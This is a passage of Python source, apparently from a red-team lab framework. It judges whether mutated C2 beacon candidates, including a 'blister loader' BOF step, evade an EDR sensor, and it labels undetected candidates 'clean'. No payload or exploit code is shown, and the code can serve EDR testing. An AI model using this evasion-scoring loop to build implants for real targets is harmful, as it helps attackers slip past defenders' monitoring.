            if telemetry_patterns:
                compiled_telemetry = []
                for pattern in telemetry_patterns:
                    try:
                        compiled_telemetry.append(re.compile(str(pattern), re.IGNORECASE))
                    except re.error:
                        continue
                telemetry_lines = [
                    line
                    for line in lines
                    if any(regex.search(line) for regex in compiled_telemetry)
                    and not CLEAN_RE.search(line)
                    and not UNAVAILABLE_RE.search(line)
                ]
            telemetry_query_ok = bool(command_ok) and not unavailable and (bool(lines) or allow_empty)
        detect_verified = bool(command_ok) and not unavailable and (bool(lines) or allow_empty)
        verified = detect_verified and telemetry_query_ok
        if telemetry_output is not None:
            verified = verified and telemetry_query_ok
        blocked = bool(blocked_alerts)
        alerted = bool(alerts)
        detected = bool(blocked or alerted)
        if blocked:
            state = STATE_BLOCKED
        elif alerted:
            state = STATE_ALERTED
        elif not verified:
            state = STATE_INCONCLUSIVE
        elif telemetry_lines:
            state = STATE_TELEMETRY_ONLY
        else:
            state = STATE_ABSENT
        return {
            "detected": detected,
            "blocked": blocked,
            "alerted": alerted,
            "telemetry_only": state == STATE_TELEMETRY_ONLY,
            "state": state,
            "uncertain": not verified,
            "telemetry_verified": verified,
            "verified": verified,
            "alerts": alerts[:20],
            "blocked_alerts": blocked_alerts[:20],
            "telemetry_lines": telemetry_lines[:20],
            "output": text[-500:],
            "telemetry_output": telemetry_text[-500:],
            "unavailable": unavailable,
        }

    def _collect_ground_truth(self, profile: Any, machine: Any, log: Any) -> dict[str, Any] | None:
        command = str(
            self.payload.get(GROUND_TRUTH_FLAG, "") or getattr(profile, "ground_truth_cmd", "") or ""
        ).strip()
        if not command:
            return None
        try:
            ok, output = self._guest_exec(machine, command, GUEST_TIMEOUT_S)
        except Exception as exc:
            return {"command_ok": False, "output": "", "lines": [], "error": str(exc)[:160]}
        lines = [line.strip() for line in str(output or "").splitlines() if line.strip()]
        return {"command_ok": bool(ok), "output": str(output or "")[-500:], "lines": lines}

    def _observe_ground_truth(
        self,
        profile: Any,
        machine: Any,
        before: dict[str, Any] | None,
        checkin: dict[str, Any],
        log: Any,
    ) -> dict[str, Any]:
        if before is None:
            return {
                "configured": False,
                "observed": bool(checkin.get("ok")),
                "source": "beacon_checkin",
                "note": "configure independent sensor for the strongest matrix evidence",
            }
        after = self._collect_ground_truth(profile, machine, log) or {}
        base_lines = {str(line) for line in (before.get("lines") or [])}
        fresh = [str(line) for line in (after.get("lines") or []) if str(line) not in base_lines]
        patterns = tuple(getattr(profile, "ground_truth_patterns", ()) or ())
        hits = self._pattern_hits("\n".join(fresh), patterns)
        command_ok = bool(before.get("command_ok")) and bool(after.get("command_ok"))
        if patterns:
            observed = command_ok and bool(hits)
        else:
            observed = command_ok and bool(fresh)
        result = {
            "configured": True,
            "observed": bool(observed),
            "source": "independent_sensor",
            "command_ok": command_ok,
            "patterns_hit": hits[:5],
            "fresh_lines": len(fresh),
            "baseline_lines": len(base_lines),
            "output": str(after.get("output", "") or "")[-300:],
        }
        log("[mutation] ground truth: " + ("observed" if observed else "NOT observed (test failed)"))
        return result

    def _run_beacon_loop(self, candidate: CandidateArtifacts, log: Any) -> dict[str, Any]:
        from modules.beacon_loop import BeaconLoopConfig, run_beacon_loop

        def authorize(command: str) -> str:
            try:
                from core.command_scope import payload_scope_refusal

                return payload_scope_refusal(command)
            except Exception:
                return ""

        interval = max(12.0, min(45.0, float(getattr(candidate, "poll_interval_s", 12.0) or 12.0)))
        report = run_beacon_loop(
            BeaconLoopConfig(
                client_id=candidate.client_id,
                goal="situational awareness and safe data discovery",
                rounds=self.beacon_loop_rounds,
                round_interval_s=interval,
                llm_enabled=False,
                platform="windows",
                pivot=False,
            ),
            log=log,
            sleep=time.sleep,
            sessions_dir=self.sessions_dir,
            authorize=authorize,
        )
        blister_ran = (
            self._wait_for_command_result(
                candidate.client_id,
                "/bof/blister_loader",
                max(120.0, interval * 8.0),
                log,
            )
            if "blister:load" in report.commands_queued
            else False
        )
        records_seen = self._records_seen(candidate.client_id)
        return {
            "verdict": report.verdict,
            "rounds_run": report.rounds_run,
            "records_seen": max(int(report.records_seen or 0), records_seen),
            "commands_queued": list(report.commands_queued),
            "blister_ran": blister_ran,
            "notes": list(report.notes),
        }

    def _records_seen(self, client_id: str) -> int:
        try:
            from modules.beacon_history import BeaconHistoryConfig, read_records

            return len(read_records(client_id, config=BeaconHistoryConfig(base_dir=self.sessions_dir.parent)))
        except Exception:
            return 0

    def _wait_for_command_result(
        self,
        client_id: str,
        marker: str,
        timeout_s: float,
        log: Any,
    ) -> bool:
        try:
            from modules.beacon_history import BeaconHistoryConfig, read_records

            config = BeaconHistoryConfig(base_dir=self.sessions_dir.parent)
            deadline = time.monotonic() + max(0.0, timeout_s)
            while True:
                try:
                    rows = read_records(client_id, config=config)
                except Exception:
                    rows = []
                for row in reversed(rows):
                    if marker in str(row.get("command", "") or ""):
                        return True
                if time.monotonic() >= deadline:
                    return False
                time.sleep(2.0)
        except Exception as exc:
            log(f"[mutation] command result wait skipped: {str(exc)[:120]}")
            return False

    def _verdict(
        self,
        accepted: bool,
        detection: dict[str, Any],
        checkin: dict[str, Any],
        control: dict[str, Any],
        ground_truth: dict[str, Any],
    ) -> str:
        if not control.get("passed"):
            return "inconclusive"
        state = str(detection.get("state", STATE_INCONCLUSIVE))
        if state in (STATE_BLOCKED, STATE_ALERTED, STATE_TELEMETRY_ONLY):
            return state
        if ground_truth.get("configured") and not ground_truth.get("observed"):
            return "test_failed"
        if state != STATE_ABSENT:
            return state
        if not checkin.get("ok"):
            return "test_failed"
        return "clean" if accepted else "rejected"

    def _matrix(
        self,
        profile: Any,
        *,
        state: str,
        verdict: str,
        canary: dict[str, Any] | None = None,
        ground_truth: dict[str, Any] | None = None,
        telemetry_verified: bool = False,
        detected: bool = False,
        blocked: bool = False,
    ) -> dict[str, Any]:
        meta = dict(getattr(profile, "matrix", {}) or {}) if profile is not None else {}
        return {
            **meta,
            "technique": meta.get("technique", "beacon_mutate"),
            "sensor": str(getattr(profile, "name", "") or ""),
            "platform": str(getattr(profile, "platform", "") or ""),
            "version": str(getattr(profile, "version", "") or "unknown"),
            "policy": str(getattr(profile, "policy", "") or "default"),
            "cloud_connectivity": str(getattr(profile, "cloud_connectivity", "") or "unknown"),
            "state": state,
            "verdict": verdict,
            "detected": bool(detected),
            "blocked": bool(blocked),
            "telemetry_verified": bool(telemetry_verified),
            "canary_passed": bool((canary or {}).get("passed")) if canary else False,
            "ground_truth_observed": bool((ground_truth or {}).get("observed")) if ground_truth else False,
        }

    def _reasons(
        self,
        checkin: dict[str, Any],
        detection: dict[str, Any],
        loop: dict[str, Any],
        baseline: dict[str, Any] | None,
        *,
        canary: dict[str, Any] | None = None,
        ground_truth: dict[str, Any] | None = None,
    ) -> list[str]:
        reasons: list[str] = []
        if canary is not None and not canary.get("passed"):
            reasons.append(f"positive control failed: {canary.get('reason', 'canary not observed')}")
        if not checkin.get("ok"):
            reasons.extend(checkin.get("reasons") or ["beacon did not check in"])
        state = str(detection.get("state", ""))
        if not detection.get("telemetry_verified") or detection.get("uncertain") or state == STATE_INCONCLUSIVE:
            reasons.append("EDR detection evidence unavailable (fail-closed)")
        if state == STATE_BLOCKED:
            reasons.append("EDR detected the candidate (blocked)")
        elif state == STATE_ALERTED or (detection.get("detected") and state not in (STATE_BLOCKED, STATE_TELEMETRY_ONLY)):
            reasons.append("EDR detected the candidate (alerted)")
        elif state == STATE_TELEMETRY_ONLY:
            reasons.append("EDR telemetry observed the candidate without an alert")
        if (
            ground_truth
            and ground_truth.get("configured")
            and not ground_truth.get("observed")
            and state == STATE_ABSENT
        ):
            reasons.append("ground truth sensor did not observe candidate execution (test failed)")
        verdict = str(loop.get("verdict", "") or "")
        if verdict not in ("success",):
            reasons.append(f"beacon_loop regression: verdict={verdict or 'missing'}")
        if int(loop.get("records_seen", 0) or 0) <= 0:
            reasons.append("beacon_loop saw no records")
        if not loop.get("commands_queued"):
            reasons.append("beacon_loop queued no commands")
        if "blister:load" in (loop.get("commands_queued") or []) and not loop.get("blister_ran", False):
            reasons.append("blister loader BOF did not complete")
        if baseline:
            if int(loop.get("records_seen", 0) or 0) < int(baseline.get("records_seen", 0) or 0):
                reasons.append("beacon_loop records decreased against baseline")
            base_hash = str(baseline.get("client_id", "") or "")
            if base_hash and loop.get("verdict") != baseline.get("verdict"):
                reasons.append("beacon_loop verdict changed against baseline")
        return reasons


__all__ = [
    "LabOracle",
    "OracleDecision",
    "StaticPrefilter",
    "DEFAULT_DWELL_SEC",
    "DETECTION_STATES",
    "STATE_ABSENT",
    "STATE_ALERTED",
    "STATE_BLOCKED",
    "STATE_INCONCLUSIVE",
    "STATE_TELEMETRY_ONLY",
]
